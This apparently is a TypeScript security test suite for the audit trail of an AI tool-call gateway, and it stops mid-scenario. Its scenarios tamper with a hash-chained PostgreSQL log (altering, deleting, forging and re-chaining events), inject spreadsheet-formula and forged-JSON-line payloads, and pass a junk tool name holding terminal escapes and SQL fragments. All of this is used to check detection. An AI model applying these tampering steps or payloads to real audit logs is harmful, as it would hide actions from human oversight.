/**
 * Attacks on the audit trail: changing what the database holds, getting a
 * secret or a forged record into the trail or into an export of it, and
 * making calls that leave no record.
 *
 * Most of these need a PostgreSQL database, named by
 * `CHAPERONE_TEST_DATABASE_URL`: the trail is only tamper-evident where it
 * is kept. Each scenario works in a schema of its own, which it drops.
 *
 * Only erasable TypeScript syntax is used: Node.js runs this file as is.
 */
import { spawn } from "node:child_process";
import { mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { PassThrough } from "node:stream";
import { fileURLToPath } from "node:url";

import { Client } from "pg";

import type { main as gatewayMain } from "../../../src/cli/main.js";
import type * as StoreModule from "../../../src/store/index.js";
import type { AuditEventInput, AuditEventRecord, Store } from "../../../src/store/index.js";
import { fakeUpstreamCommand } from "../../fixtures/fake-upstream.ts";
import type { TestSchema } from "../../fixtures/postgres.ts";
import { createTestSchema, TEST_DATABASE_ENV, testDatabaseUrl } from "../../fixtures/postgres.ts";
import { startRelay } from "../../fixtures/relay.ts";
import { DATABASE_URL_ENV, responseTo, until } from "./gateway.ts";
import type { Probe } from "./probe.ts";
import { answersTo, echoed, probe, referencePolicy, resultText, toolCall } from "./probe.ts";
import type { Scenario, ScenarioResult } from "./types.ts";
import { findings } from "./types.ts";
import type { Answer } from "./ui.ts";
import { hasHiddenCharacter, ownMarkupOnly, startInterface, visitor } from "./ui.ts";

const DIST = new URL("../../../dist/", import.meta.url);
const BIN = fileURLToPath(new URL("cli/bin.js", DIST));

const ALLOWLIST = "generic-allowlist";
/** A tool the allowlist allows, and one it denies by rule. */
const ALLOWED_TOOL = "echo";
const DENIED_TOOL = "delete_item";
/** What a call is answered with when its decision cannot be recorded. */
const AUDIT_UNAVAILABLE_TEXT = "Blocked: the audit log is unavailable.";
const REDACTED = "[REDACTED]";
/** SQLSTATE of the trigger that keeps the audit table insert-only. */
const INSERT_ONLY_STATE = "23001";
const INSTANCE = "00000000-0000-4000-8000-0000000000f0";
const T0 = Date.parse("2026-12-01T00:00:00.000Z");
/** How many events the trails that get tampered with hold. */
const SEEDED = 6;
/** The event the tampering is aimed at: a denied call. */
const TARGET = 3;

function asRecord(value: unknown): Record<string, unknown> | undefined {
  return typeof value === "object" && value !== null && !Array.isArray(value)
    ? (value as Record<string, unknown>)
    : undefined;
}

function uuid(n: number): string {
  return `00000000-0000-4000-8000-${n.toString(16).padStart(12, "0")}`;
}

/** JSON text with the keys of every object in order, to compare values a database has reordered. */
function ordered(value: unknown): string {
  return JSON.stringify(value, (_key, inner: unknown) => {
    const record = asRecord(inner);
    return record === undefined
      ? inner
      : Object.fromEntries(Object.entries(record).sort(([a], [b]) => (a < b ? -1 : 1)));
  });
}

export interface CommandOutcome {
  readonly code: number;
  readonly stdout: string;
  readonly stderr: string;
}

export interface Database {
  readonly schema: TestSchema;
  /** Connection URL of the schema, as a gateway or a command is given it. */
  readonly url: string;
  /** A store on the schema, already migrated. */
  readonly store: Store;
  readonly module: typeof StoreModule;
  /**
   * Runs a command of the compiled command line against the schema, with
   * `env` added to its environment.
   */
  command(args: readonly string[], env?: Readonly<Record<string, string>>): Promise<CommandOutcome>;
  /** Every event of the trail, in order. */
  events(): Promise<AuditEventRecord[]>;
  /** Every row of the audit table as text, in order. */
  rows(): Promise<string[]>;
  /** Lets the owner of the table change it, as someone who took over the database would. */
  disableTrigger(): Promise<void>;
}

function databaseUrl(): string {
  const url = testDatabaseUrl();
  if (url === undefined) {
    throw new Error(
      `this case needs a PostgreSQL database: set ${TEST_DATABASE_ENV} (\`npm run db:up\` starts one)`,
    );
  }
  return url;
}

/** Runs `action` with a migrated schema of its own, which is dropped afterwards. */
export async function withDatabase<T>(
  directory: string,
  action: (database: Database) => Promise<T>,
): Promise<T> {
  const base = databaseUrl();
  const module = (await import(new URL("store/index.js", DIST).href)) as typeof StoreModule;
  const { main } = (await import(new URL("cli/main.js", DIST).href)) as {
    main: typeof gatewayMain;
  };
  const schema = await createTestSchema(base);
  const store = module.createPostgresStore({ url: schema.url });
  try {
    await store.migrate();
    const commandDirectory = join(directory, "command");
    mkdirSync(commandDirectory, { recursive: true });
    const configFile = join(commandDirectory, "chaperone.config.yaml");
    writeFileSync(
      configFile,
      JSON.stringify({
        version: 1,
        upstream: { name: "none", command: process.execPath },
        policy: { path: "policy.yaml" },
        actor: { id: "auditor" },
        store: { driver: "postgres", url: `\${${DATABASE_URL_ENV}}` },
      }),
    );
    const command = async (
      args: readonly string[],
      env: Readonly<Record<string, string>> = {},
    ): Promise<CommandOutcome> => {
      const stdin = new PassThrough();
      const stdout = new PassThrough();
      const stderr = new PassThrough();
      const out: Buffer[] = [];
      const err: Buffer[] = [];
      stdout.on("data", (chunk: Buffer) => out.push(chunk));
      stderr.on("data", (chunk: Buffer) => err.push(chunk));
      stdin.end();
      const code = await main([...args, "--config", configFile], {
        env: { ...env, [DATABASE_URL_ENV]: schema.url },
        cwd: commandDirectory,
        stdin,
        stdout,
        stderr,
        onSignal: () => () => undefined,
        onFatal: () => () => undefined,
        exit: () => undefined,
      });
      return {
        code,
        stdout: Buffer.concat(out).toString("utf8"),
        stderr: Buffer.concat(err).toString("utf8"),
      };
    };
    return await action({
      schema,
      url: schema.url,
      store,
      module,
      command,
      events: async () => {
        const events: AuditEventRecord[] = [];
        for await (const record of store.iterateAudit()) {
          events.push(record);
        }
        return events;
      },
      rows: async () => {
        const found = await schema.admin.query<{ row: string }>(
          "SELECT audit_events::text AS row FROM audit_events ORDER BY seq",
        );
        return found.rows.map((row) => row.row);
      },
      disableTrigger: async () => {
        await schema.admin.query(
          "ALTER TABLE audit_events DISABLE TRIGGER audit_events_insert_only",
        );
      },
    });
  } finally {
    await store.close().catch(() => undefined);
    await schema.drop();
  }
}

/** Event `n` of a seeded trail. Event {@link TARGET} is a denied call; the others were allowed. */
function seeded(n: number): AuditEventInput {
  return {
    id: uuid(n),
    ts: new Date(T0 + n * 60_000),
    eventType: "call_decision",
    gatewayInstance: INSTANCE,
    actor: "alice",
    upstream: "demo",
    callId: uuid(1000 + n),
    tool: n === TARGET ? "delete_item" : "read_item",
    decision: n === TARGET ? "deny" : "allow",
    ruleId: n === TARGET ? "no-destructive-tools" : "read-only-tools",
  };
}

/** Writes a trail of {@link SEEDED} events through the store, as gateways do. */
async function seed(database: Database): Promise<void> {
  for (let n = 1; n <= SEEDED; n += 1) {
    await database.store.appendAudit(seeded(n));
  }
}

interface Verification {
  readonly code: number;
  /** `intact`, `NOT intact`, or `undefined` when the command said neither. */
  readonly state: string | undefined;
  readonly problem: string | undefined;
  readonly seq: string | undefined;
}

/** Runs `chaperone audit verify` and reads its answer. */
async function verify(database: Database, expectHead?: string): Promise<Verification> {
  const outcome = await database.command([
    "audit",
    "verify",
    ...(expectHead === undefined ? [] : ["--expect-head", expectHead]),
  ]);
  const field = (name: string): string | undefined =>
    new RegExp(`^${name}: (.+)$`, "m").exec(outcome.stdout)?.[1];
  return {
    code: outcome.code,
    state: field("audit trail"),
    problem: field("problem"),
    seq: field("seq"),
  };
}

/** The hash `chaperone audit head` prints, to be kept outside the database. */
async function notedHead(database: Database): Promise<string> {
  const outcome = await database.command(["audit", "head"]);
  const hash = /^hash: ([0-9a-f]{64})$/m.exec(outcome.stdout)?.[1];
  if (outcome.code !== 0 || hash === undefined) {
    throw new Error("audit head did not print the hash of the last event");
  }
  return hash;
}

/**
 * Gives every event from `fromSeq` on the hashes it would have had if the
 * rows had been written as they are now: what someone who can write to the
 * table and knows how the chain is computed does to cover a change.
 */
async function rechain(database: Database, fromSeq: number): Promise<void> {
  let previous: string | null = null;
  for (const record of await database.events()) {
    if (record.seq >= fromSeq) {
      const hash = database.module.auditEventHash(previous, record);
      await database.schema.admin.query(
        "UPDATE audit_events SET prev_hash = $1, hash = $2 WHERE seq = $3",
        [previous, hash, record.seq],
      );
      previous = hash;
    } else {
      previous = record.hash;
    }
  }
}

/** A scenario about a trail that someone with the database in hand tampers with. */
function tampering(spec: {
  /** Changes the trail. Returns the hash noted before the change, when the check uses one. */
  readonly tamper: (database: Database) => Promise<string | undefined>;
  /** What `audit verify` must say for the change to count as detected. */
  readonly problem: string;
  readonly seq: number;
  readonly evidence: string;
}): Scenario {
  return ({ directory }) =>
    withDatabase(directory, async (database) => {
      await seed(database);
      const before = await verify(database);
      if (before.code !== 0 || before.state !== "intact") {
        throw new Error("the trail did not verify before it was tampered with");
      }
      await database.disableTrigger();
      const head = await spec.tamper(database);
      const after = await verify(database, head);
      const found = findings();
      found.expect(after.code === 1, `audit verify exited with ${String(after.code)}`);
      found.expect(
        after.state === "NOT intact",
        "audit verify did not say the trail is not intact",
      );
      found.expect(
        after.problem === spec.problem && after.seq === String(spec.seq),
        `audit verify reported ${String(after.problem)} at ${String(after.seq)}`,
      );
      return found.conclude(spec.evidence);
    });
}

/**
 * A scenario about a change `audit verify` cannot see without a hash kept
 * outside the database: `allowed` while the changed trail still verifies.
 */
function undetectedTampering(spec: {
  readonly tamper: (database: Database) => Promise<void>;
  readonly evidence: string;
}): Scenario {
  return ({ directory }) =>
    withDatabase(directory, async (database): Promise<ScenarioResult> => {
      await seed(database);
      await database.disableTrigger();
      await spec.tamper(database);
      const after = await verify(database);
      return after.code === 0 && after.state === "intact"
        ? { observed: "allowed", evidence: spec.evidence }
        : {
            observed: "blocked",
            evidence: `audit verify reported ${String(after.problem)} at ${String(after.seq)} without an expected head.`,
          };
    });
}

const removeTail = async (database: Database): Promise<void> => {
  await database.schema.admin.query("DELETE FROM audit_events WHERE seq > $1", [SEEDED - 2]);
};

const rewriteTail = async (database: Database): Promise<void> => {
  await database.schema.admin.query(
    "UPDATE audit_events SET decision = 'allow', rule_id = 'read-only-tools' WHERE seq = $1",
    [TARGET],
  );
  await rechain(database, TARGET);
};

/** ATK-F-01: the decision of an event changed in the database. */
export const decisionChangedInDatabase = tampering({
  tamper: async (database) => {
    await database.schema.admin.query("UPDATE audit_events SET decision = 'allow' WHERE seq = $1", [
      TARGET,
    ]);
    return undefined;
  },
  problem: "hash_mismatch",
  seq: TARGET,
  evidence:
    "With the insert-only trigger disabled by the table's owner, the `decision` of the third of " +
    "six events was changed from `deny` to `allow`. `audit verify` exited with 1 and named that " +
    "event: `hash_mismatch` at position 3.",
});

/** ATK-F-02: an event removed from the middle. */
export const eventRemovedFromMiddle = tampering({
  tamper: async (database) => {
    await database.schema.admin.query("DELETE FROM audit_events WHERE seq = $1", [TARGET]);
    return undefined;
  },
  problem: "broken_link",
  seq: TARGET + 1,
  evidence:
    "With the trigger disabled, the third of six events was deleted. `audit verify` exited " +
    "with 1 and named the event that followed it: `broken_link` at position 4.",
});

/** ATK-F-03: a forged event, with a hash that is right for it, put in the middle. */
export const forgedEventInserted = tampering({
  tamper: async (database) => {
    const admin = database.schema.admin;
    // Room for one more position after the target.
    await admin.query("UPDATE audit_events SET seq = seq + 100 WHERE seq > $1", [TARGET]);
    await admin.query(
      `INSERT INTO audit_events
         SELECT (jsonb_populate_record(original, $2::jsonb)).*
           FROM audit_events AS original WHERE original.seq = $1`,
      [
        TARGET,
        JSON.stringify({
          seq: TARGET + 1,
          id: uuid(900),
          call_id: uuid(1900),
          tool: "read_item",
          decision: "allow",
          rule_id: "read-only-tools",
        }),
      ],
    );
    const events = await database.events();
    const before = events.find((record) => record.seq === TARGET);
    const forged = events.find((record) => record.seq === TARGET + 1);
    if (before === undefined || forged === undefined) {
      throw new Error("the forged event was not inserted");
    }
    await admin.query("UPDATE audit_events SET prev_hash = $1, hash = $2 WHERE seq = $3", [
      before.hash,
      database.module.auditEventHash(before.hash, forged),
      forged.seq,
    ]);
    return undefined;
  },
  problem: "broken_link",
  seq: TARGET + 101,
  evidence:
    "With the trigger disabled, an event was inserted after the third one, chained to it and " +
    "carrying the hash that is right for its content. `audit verify` exited with 1 at the " +
    "event that used to follow the third: `broken_link`, because it is chained to the third " +
    "event and not to the forged one.",
});

/** ATK-F-04: two events exchanged. */
export const eventsSwapped = tampering({
  tamper: async (database) => {
    const admin = database.schema.admin;
    await admin.query("UPDATE audit_events SET seq = 1000 WHERE seq = $1", [TARGET]);
    await admin.query("UPDATE audit_events SET seq = $1 WHERE seq = $2", [TARGET, TARGET + 1]);
    await admin.query("UPDATE audit_events SET seq = $1 WHERE seq = 1000", [TARGET + 1]);
    return undefined;
  },
  problem: "broken_link",
  seq: TARGET,
  evidence:
    "With the trigger disabled, the third and the fourth of six events exchanged positions. " +
    "`audit verify` exited with 1 at the first of the two: `broken_link` at position 3.",
});

/** ATK-F-05: the last events removed, checked without a hash kept elsewhere. */
export const tailRemoved = undetectedTampering({
  tamper: removeTail,
  evidence:
    "With the trigger disabled, the last two of six events were deleted. `audit verify` " +
    "without `--expect-head` exited with 0 and reported four events, intact: what is left is a " +
    "chain that fits.",
});

/** ATK-F-06: an event changed and every hash from it on computed again, checked without a hash kept elsewhere. */
export const tailRewritten = undetectedTampering({
  tamper: rewriteTail,
  evidence:
    "With the trigger disabled, the third of six events was changed from `deny` to `allow` and " +
    "the hashes of that event and of the three after it were computed again. `audit verify` " +
    "without `--expect-head` exited with 0: the rewritten chain fits.",
});

/** ATK-F-21: the last events removed, checked against the hash noted before. */
export const tailRemovedWithHead = tampering({
  tamper: async (database) => {
    const head = await notedHead(database);
    await removeTail(database);
    return head;
  },
  problem: "head_mismatch",
  seq: SEEDED - 2,
  evidence:
    "The hash `audit head` printed was noted, and then, with the trigger disabled, the last two " +
    "of six events were deleted. `audit verify --expect-head` with the noted hash exited with " +
    "1: `head_mismatch`, the trail no longer ends where it did.",
});

/** ATK-F-22: the rewritten tail, checked against the hash noted before. */
export const tailRewrittenWithHead = tampering({
  tamper: async (database) => {
    const head = await notedHead(database);
    await rewriteTail(database);
    return head;
  },
  problem: "head_mismatch",
  seq: SEEDED,
  evidence:
    "The hash `audit head` printed was noted, and then, with the trigger disabled, the third of " +
    "six events was changed and every hash from it on computed again. `audit verify " +
    "--expect-head` with the noted hash exited with 1: `head_mismatch`.",
});

/** ATK-F-07: the application's own connection tries to change the trail. */
export const updateThroughApplicationConnection: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    await seed(database);
    const before = await database.rows();
    const found = findings();
    const client = new Client({ connectionString: database.url });
    await client.connect();
    try {
      for (const statement of [
        "UPDATE audit_events SET decision = 'allow' WHERE seq = 3",
        "UPDATE audit_events SET decision = 'allow' WHERE false",
        "DELETE FROM audit_events WHERE seq = 3",
        "DELETE FROM audit_events",
        "TRUNCATE audit_events",
        "INSERT INTO audit_events SELECT * FROM audit_events WHERE seq = 3 " +
          "ON CONFLICT (seq) DO UPDATE SET decision = 'allow'",
      ]) {
        const state = await client.query(statement).then(
          () => "success",
          (error: unknown) => String(asRecord(error)?.["code"]),
        );
        found.expect(
          state === INSERT_ONLY_STATE,
          `a statement that changes the trail ended with ${state}`,
        );
      }
    } finally {
      await client.end();
    }
    found.expect(ordered(await database.rows()) === ordered(before), "the rows changed");
    const after = await verify(database);
    found.expect(after.code === 0 && after.state === "intact", "the trail no longer verifies");
    return found.conclude(
      "Through a connection like the gateway's own, six statements that change or remove " +
        "events (`UPDATE`, also one that matches no row and one inside `ON CONFLICT`; `DELETE` " +
        "of one row and of all; `TRUNCATE`) were each refused by the insert-only trigger with " +
        "SQLSTATE 23001. Every row is as it was and the trail verifies.",
    );
  });

/** Sends `attack` to a gateway that records its trail in `database`, and reads the trail back. */
async function recorded(
  directory: string,
  database: Database,
  attack: Parameters<typeof probe>[0]["attack"],
): Promise<{ readonly result: Probe; readonly events: AuditEventRecord[] }> {
  const result = await probe({
    directory: join(directory, "gateway"),
    policy: referencePolicy(ALLOWLIST),
    databaseUrl: database.url,
    attack,
  });
  return { result, events: await database.events() };
}

/** `_meta` of a request by a client that names itself. */
function clientMeta(name: string, version: string): Record<string, unknown> {
  return {
    _meta: {
      "io.modelcontextprotocol/protocolVersion": "2026-07-28",
      "io.modelcontextprotocol/clientInfo": { name, version },
    },
  };
}

function lines(text: string): string[] {
  return text.split("\n").slice(0, -1);
}

function parsed(text: string): unknown {
  try {
    return JSON.parse(text) as unknown;
  } catch {
    return undefined;
  }
}

/** Reads CSV as RFC 4180 describes it, with line feeds between records. `undefined` for anything else. */
function parseCsv(text: string): string[][] | undefined {
  const rows: string[][] = [];
  let row: string[] = [];
  let index = 0;
  while (index < text.length) {
    let cell = "";
    if (text[index] === '"') {
      index += 1;
      for (;;) {
        const end = text.indexOf('"', index);
        if (end === -1) {
          return undefined;
        }
        cell += text.slice(index, end);
        index = end + 1;
        if (text[index] !== '"') {
          break;
        }
        cell += '"';
        index += 1;
      }
    } else {
      const end = /[,\n]/.exec(text.slice(index));
      const length = end === null ? text.length - index : end.index;
      cell = text.slice(index, index + length);
      if (cell.includes('"') || cell.includes("\r")) {
        return undefined;
      }
      index += length;
    }
    row.push(cell);
    if (text[index] === ",") {
      index += 1;
    } else if (text[index] === "\n") {
      index += 1;
      rows.push(row);
      row = [];
    } else {
      return undefined;
    }
  }
  return row.length === 0 ? rows : undefined;
}

const FORGED_LINE = '{"seq":1,"event_type":"gateway_stop","decision":"allow","hash":"00"}';

/** ATK-F-08: arguments built to break a JSON-lines export apart. */
export const forgedLinesInExport: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const sent = {
      note: `first line\n${FORGED_LINE}\nlast line`,
      [`key\n${FORGED_LINE}`]: "\u2028\u2029\r\n\u0085",
      list: [`\n${FORGED_LINE}\n`],
    };
    const { events } = await recorded(directory, database, (gateway) =>
      gateway.send(toolCall(1, ALLOWED_TOOL, sent)),
    );
    const exported = await database.command(["audit", "export", "--format", "jsonl"]);
    const records = lines(exported.stdout).map(parsed).map(asRecord);
    const found = findings();
    found.expect(exported.code === 0, `audit export exited with ${String(exported.code)}`);
    found.expect(
      events.length === 4 && records.length === events.length,
      `${String(events.length)} events were exported as ${String(records.length)} lines`,
    );
    found.expect(
      records.every((record, index) => record?.["seq"] === events[index]?.seq),
      "a line of the export is not the event at its position",
    );
    found.expect(
      !/[\r\u2028\u2029\u0085]/.test(exported.stdout),
      "the export holds a character some readers take for a line break",
    );
    const decision = records.find((record) => record?.["event_type"] === "call_decision");
    found.expect(
      ordered(decision?.["args_redacted"]) === ordered(sent),
      "the arguments in the export are not the ones that were sent",
    );
    return found.conclude(
      "A call whose argument values and keys hold line breaks, Unicode line separators and a " +
        "complete made-up event was recorded and exported with `audit export --format jsonl`. " +
        "The export has four lines for the four events of the trail, each one a JSON object " +
        "at its own position, and the arguments read back from it are the ones that were sent.",
    );
  });

const FORMULAS = ["=1+1", "+1+1", "-1+1", "@SUM(1+1)", "\t=1+1", "\r=1+1"];

/** ATK-F-09: spreadsheet formulas in everything a client chooses. */
export const formulasInExport: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const tool = '=HYPERLINK("http://example.invalid/?"&A1,"open")';
    const { events } = await recorded(directory, database, async (gateway) => {
      for (const [index, formula] of FORMULAS.entries()) {
        await gateway.send(
          toolCall(`${formula}#${String(index)}`, index === 0 ? tool : formula, FORMULAS, {
            ...clientMeta(formula, formula),
          }),
        );
      }
    });
    const exported = await database.command(["audit", "export", "--format", "csv"]);
    const table = parseCsv(exported.stdout);
    const found = findings();
    found.expect(exported.code === 0, `audit export exited with ${String(exported.code)}`);
    found.expect(table !== undefined, "the export is not CSV");
    found.expect(
      table?.length === events.length + 1,
      "the export does not have one record per event",
    );
    const cells = (table ?? []).slice(1).flat();
    found.expect(
      !cells.some((cell) => /^[=+\-@\t\r]/.test(cell)),
      "a cell of the export begins as a formula does",
    );
    const header = table?.[0] ?? [];
    const toolCells = (table ?? []).slice(1).map((row) => row[header.indexOf("tool")]);
    found.expect(
      toolCells.includes(`'${tool}`) && FORMULAS.slice(1).every((f) => toolCells.includes(`'${f}`)),
      "a tool name is not in the export with an apostrophe in front",
    );
    return found.conclude(
      "Six calls whose tool name, client name, client version and argument values " +
        "begin with `=`, `+`, `-`, `@`, a tab or a carriage return were recorded and exported " +
        "with `audit export --format csv`. The export is valid CSV with one record per event, " +
        "no cell begins with one of those characters, and each tool name is there in full " +
        "behind an apostrophe.",
    );
  });

/** A secret is a value no part of the gateway's output may hold. */
function nowhere(result: Probe, secret: string): boolean {
  return !echoed(result, secret) && !JSON.stringify(result.auditEvents).includes(secret);
}

/** Sends one allowed call to a gateway whose trail goes to stderr, and reports what the trail holds of it. */
async function auditedCall(
  directory: string,
  args: unknown,
): Promise<{ readonly result: Probe; readonly recordedArgs: string; readonly forwarded: boolean }> {
  const result = await probe({
    directory,
    policy: referencePolicy(ALLOWLIST),
    attack: (gateway) => gateway.send(toolCall(1, ALLOWED_TOOL, args)),
  });
  const decision = result.auditEvents.find((event) => event["event_type"] === "call_decision");
  if (result.exitCode !== 0 || decision === undefined) {
    throw new Error("the gateway did not record the call and exit cleanly");
  }
  return {
    result,
    recordedArgs: JSON.stringify(decision["args_redacted"]),
    forwarded:
      result.toolCalls.length === 1 &&
      ordered(asRecord(result.toolCalls[0]?.["params"])?.["arguments"]) === ordered(args),
  };
}

/** A scenario about a secret that must be left out of the trail and still reach the tool. */
function redacted(spec: {
  readonly secret: string;
  readonly args: unknown;
  readonly evidence: string;
}): Scenario {
  return async ({ directory }) => {
    const call = await auditedCall(directory, spec.args);
    const found = findings();
    found.expect(nowhere(call.result, spec.secret), "the secret is in what the gateway wrote");
    found.expect(call.recordedArgs.includes(REDACTED), "nothing was redacted");
    found.expect(call.forwarded, "the tool did not receive the arguments as they were sent");
    return found.conclude(spec.evidence);
  };
}

/** A scenario about a secret the patterns do not know: `allowed` while the trail holds it. */
function notRedacted(spec: {
  readonly parts: readonly string[];
  readonly args: unknown;
  readonly evidence: string;
}): Scenario {
  return async ({ directory }): Promise<ScenarioResult> => {
    const call = await auditedCall(directory, spec.args);
    return spec.parts.every((part) => call.recordedArgs.includes(part))
      ? { observed: "allowed", evidence: spec.evidence }
      : { observed: "blocked", evidence: "The trail does not hold the secret." };
  };
}

// Made up, and put together here so that no file holds anything shaped like a credential.
const PASSWORD = ["correct", "horse", "battery", "staple"].join("-");
const BEARER_TOKEN = ["made", "up", "token", "0123456789"].join("_");
const ACCESS_KEY_PARTS = ["AKIA" + "QQQQ", "QQQQ" + "QQQQQQQQ"] as const;

/** ATK-F-10: a password under a key five levels down. */
export const passwordFiveLevelsDown = redacted({
  secret: PASSWORD,
  args: { a: { b: { c: { d: { password: PASSWORD, user: "alice" } } } } },
  evidence:
    "An allowed call carried a password under the key `password`, five objects deep. The " +
    "audit event holds `[REDACTED]` in its place, the password is nowhere in the trail or in " +
    "the gateway's log, and the tool received the arguments as they were sent.",
});

/** ATK-F-11: a password under a key of an object inside a list. */
export const passwordInListOfObjects = redacted({
  secret: PASSWORD,
  args: { servers: [{ host: "one" }, { host: "two", passwd: PASSWORD }, [{ Password: PASSWORD }]] },
  evidence:
    "An allowed call carried a password under `passwd` in an object of a list, and under " +
    "`Password` in a list inside that list. The audit event holds `[REDACTED]` in both places, " +
    "the password is nowhere in the trail or in the gateway's log, and the tool received the " +
    "arguments as they were sent.",
});

/** ATK-F-12: a bearer token in the value of a key that says nothing. */
export const bearerTokenInHarmlessKey = redacted({
  secret: BEARER_TOKEN,
  args: { note: `call the API with Authorization: Bearer ${BEARER_TOKEN} and report back` },
  evidence:
    "An allowed call carried `Bearer <token>` inside the text of a key named `note`. The " +
    "audit event holds the text with `[REDACTED]` where the token was, the token is nowhere " +
    "in the trail or in the gateway's log, and the tool received the arguments as they were sent.",
});

/** ATK-F-13: a secret cut in two, each half under a key of its own. */
export const secretSplitInTwoKeys = notRedacted({
  parts: ACCESS_KEY_PARTS,
  args: { first_half: ACCESS_KEY_PARTS[0], second_half: ACCESS_KEY_PARTS[1] },
  evidence:
    "A value with the form of an access key was sent in two halves under two ordinary keys. " +
    "Neither half matches a pattern, and the audit event holds both.",
});

/** ATK-F-14: a secret in base64 inside a value. */
export const secretInBase64 = notRedacted({
  parts: [Buffer.from(`password=${PASSWORD}`, "utf8").toString("base64")],
  args: { blob: Buffer.from(`password=${PASSWORD}`, "utf8").toString("base64") },
  evidence:
    "`password=<password>` was sent in base64 under an ordinary key. Redaction looks at the " +
    "text as it is and does not decode it: the audit event holds the encoded value.",
});

const HUGE_ARGUMENT_LENGTH = 3_000_000;
/** Nothing of an event with truncated arguments comes near this many characters. */
const TRUNCATED_EVENT_LENGTH = 32_768;

/** ATK-F-15: three megabytes of arguments. */
export const argumentsOf3Mb: Scenario = async ({ directory }) => {
  const result = await probe({
    directory,
    policy: referencePolicy(ALLOWLIST),
    attack: (gateway) =>
      gateway.send(toolCall(1, DENIED_TOOL, { blob: "x".repeat(HUGE_ARGUMENT_LENGTH) })),
  });
  const decisions = result.auditEvents.filter((event) => event["event_type"] === "call_decision");
  const found = findings();
  found.expect(result.exitCode === 0, "the gateway did not exit cleanly");
  found.expect(decisions.length === 1, "the call was not recorded once");
  found.expect(decisions[0]?.["args_truncated"] === true, "the event does not say truncated");
  found.expect(
    JSON.stringify(decisions[0] ?? null).length < TRUNCATED_EVENT_LENGTH,
    "the event holds more than the limit for arguments allows",
  );
  found.expect(
    typeof decisions[0]?.["args_fingerprint"] === "string",
    "the event has no fingerprint of the whole arguments",
  );
  found.expect(result.auditEvents.length === 4, "the trail does not have its four events");
  found.expect(answersTo(result, 1).length === 1, "the call was not answered once");
  return found.conclude(
    "A call with 3,000,000 characters of arguments was recorded: its event says the arguments " +
      "were truncated, holds a few kilobytes of them (`audit.max_arg_bytes` is 8,192 by " +
      "default) and the fingerprint of the whole, and the trail has the four events it should.",
  );
};

/** ATK-F-16: the database taken away so that calls would run without a record. */
export const databaseTakenDown: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const through = new URL(database.url);
    const relay = await startRelay(
      through.hostname,
      Number(through.port === "" ? 5432 : through.port),
    );
    through.hostname = "127.0.0.1";
    through.port = String(relay.port);
    let result: Probe;
    try {
      result = await probe({
        directory: join(directory, "gateway"),
        policy: referencePolicy(ALLOWLIST),
        databaseUrl: through.toString(),
        attack: async (gateway) => {
          await gateway.send(toolCall(1, ALLOWED_TOOL, { text: "before" }));
          await gateway.output(responseTo(1), "the answer to the call made with the database up");
          await relay.cut();
          await gateway.send(toolCall(2, ALLOWED_TOOL, { text: "after" }));
          await gateway.output(responseTo(2), "the answer to the call made with the database down");
        },
      });
    } finally {
      await relay.cut();
    }
    const events = await database.events();
    const found = findings();
    found.expect(
      result.toolCalls.length === 1 && result.toolCalls[0]?.["id"] === 1,
      "a call reached the upstream while the database was down",
    );
    const denial = answersTo(result, 2);
    found.expect(
      denial.length === 1 && resultText(denial[0]) === AUDIT_UNAVAILABLE_TEXT,
      "the call made with the database down was not answered as one that cannot be recorded",
    );
    found.expect(
      result.decisions.at(-1)?.cause === "audit_unavailable",
      "the gateway did not deny the call for lack of an audit trail",
    );
    found.expect(
      events.filter((event) => event.eventType === "call_decision").length === 1,
      "the trail does not hold exactly the decision made with the database up",
    );
    return found.conclude(
      "A gateway recorded an allowed call in its database, and then every connection to the " +
        "database was cut and new ones refused. The same call sent again was denied with " +
        "`Blocked: the audit log is unavailable.` and did not reach the upstream " +
        "(`audit.on_failure` is `deny` by default); the trail holds the one decision made " +
        "while the database was up.",
    );
  });

/** ATK-F-17: a client that gives itself the name of someone else. */
export const clientNameImitatesActor: Scenario = async ({ directory }) => {
  const impostor = "security-officer (actor: root)";
  const result = await probe({
    directory,
    policy: referencePolicy(ALLOWLIST),
    attack: (gateway) =>
      gateway.send(toolCall(1, ALLOWED_TOOL, {}, clientMeta(impostor, "actor=root"))),
  });
  const decisions = result.auditEvents.filter((event) => event["event_type"] === "call_decision");
  const found = findings();
  found.expect(result.exitCode === 0, "the gateway did not exit cleanly");
  found.expect(
    decisions.length === 1 && decisions[0]?.["client_name"] === impostor,
    "the name the client gave itself is not in the field for it",
  );
  found.expect(
    result.auditEvents.every((event) => event["actor"] === "attacker"),
    "an event names an actor other than the configured one",
  );
  return found.conclude(
    "A client named itself after another person and a made-up actor. Every event of the trail " +
      "names the actor of the configuration in `actor`; what the client called itself is in " +
      "`client_name`, a field of its own that the documentation says not to trust.",
  );
};

/** 256 UTF-16 code units that start as plain text and go on as everything a terminal or a parser acts on. */
export function junkToolName(): string {
  const parts = [
    "\u001b[2J\u001b[31m",
    "\u202e",
    '","decision":"allow"',
    "\n",
    "\r",
    "\u0000",
    "\t",
    "'; --",
    "\\",
    "\u2028",
    "\ud83d\udca5",
    "\u200b",
    "\u0007",
  ];
  let name = "x";
  for (let index = 0; name.length < 256; index += 1) {
    name += parts[index % parts.length] ?? "";
  }
  const cut = name.slice(0, 255);
  // Never half of a surrogate pair: the name has to survive being written as UTF-8.
  return `${/[\ud800-\udbff]$/.test(cut) ? `${cut.slice(0, 254)}y` : cut}z`;
}

/** The audit page of the web interface, as an approver registered for the purpose reads it. */
async function auditPage(directory: string, database: Database): Promise<Answer> {
  const added = await database.command(["approver", "add", "trail-reader"]);
  const token = /^token: (\S+)$/m.exec(added.stdout)?.[1];
  if (added.code !== 0 || token === undefined) {
    throw new Error("the approver could not be registered");
  }
  const ui = await startInterface(directory, database);
  try {
    const browser = visitor(ui.base);
    if ((await browser.signIn(token)).status !== 200) {
      throw new Error("the approver could not sign in");
    }
    return await browser.get("/audit");
  } finally {
    await ui.close();
  }
}

/** ATK-F-18: a tool name of 256 characters of junk. */
export const junkToolNameRecorded: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const name = junkToolName();
    const { result, events } = await recorded(directory, database, (gateway) =>
      gateway.send(toolCall(1, name, {})),
    );
    const found = findings();
    found.expect(result.exitCode === 0, "the gateway did not exit cleanly");
    found.expect(result.toolCalls.length === 0, "the call reached the upstream");
    found.expect(
